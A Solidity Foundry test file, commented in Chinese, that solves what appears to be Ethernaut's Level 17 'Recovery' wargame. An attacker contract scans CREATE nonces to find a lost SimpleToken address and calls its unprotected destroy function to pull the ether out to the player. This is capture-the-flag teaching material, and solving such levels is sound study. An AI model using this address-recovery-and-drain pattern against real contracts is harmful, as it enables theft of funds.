// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {RecoveryFactory} from "../src/levels/RecoveryFactory.sol";
import {Recovery} from "../src/levels/Recovery.sol";

interface ISimpleToken {
    function destroy(address payable _to) external;
}

// 链上找回法：CREATE 地址 = keccak256(rlp([deployer, nonce]))[12:]
// 不知道 nonce 就暴力扫，code.length > 0 即命中
contract RecoveryAttacker {
    function recover(address _deployer, address payable _recipient) external {
        for (uint256 nonce = 0; nonce < 20; nonce++) {
            address candidate = address(
                uint160(
                    uint256(keccak256(abi.encodePacked(uint8(0xd6), uint8(0x94), _deployer, uint8(nonce))))
                )
            );
            if (candidate.code.length > 0) {
                ISimpleToken(candidate).destroy(_recipient);
                return;
            }
        }
        revert("token not found");
    }
}

// Level 17: Recovery
// Recovery 部署 SimpleToken 后弄丢地址 → 用 CREATE 地址公式扫 nonce 找回 → destroy 取回 ETH
contract Level17_Recovery_Test is Test {
    address public player = makeAddr("player");
    RecoveryFactory public factory;
    Recovery public instance;

    function setUp() public {
        factory = new RecoveryFactory();
        instance = Recovery(factory.createInstance{value: 0.001 ether}(player));
    }

    function test_Solve() public {
        // 交叉验证：Foundry 原生 CREATE 地址计算 vs 链上 RLP 公式
        // Recovery 部署 SimpleToken 时 nonce = 1（nonce 0 是它自己诞生时）
        address expected = vm.computeCreateAddress(address(instance), 1);
        address viaFormula = address(
            uint160(uint256(keccak256(abi.encodePacked(uint8(0xd6), uint8(0x94), address(instance), uint8(1)))))
        );
        assertEq(viaFormula, expected, "RLP formula mismatch");
        assertGt(expected.code.length, 0, "token contract should exist at predicted address");

        // 攻击：扫描 nonce 找回 SimpleToken，销毁并转回 player
        RecoveryAttacker attacker = new RecoveryAttacker();
        attacker.recover(address(instance), payable(player));

        assertEq(player.balance, 0.001 ether, "player did not receive lost ether");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 17 not cleared"
        );
    }
}
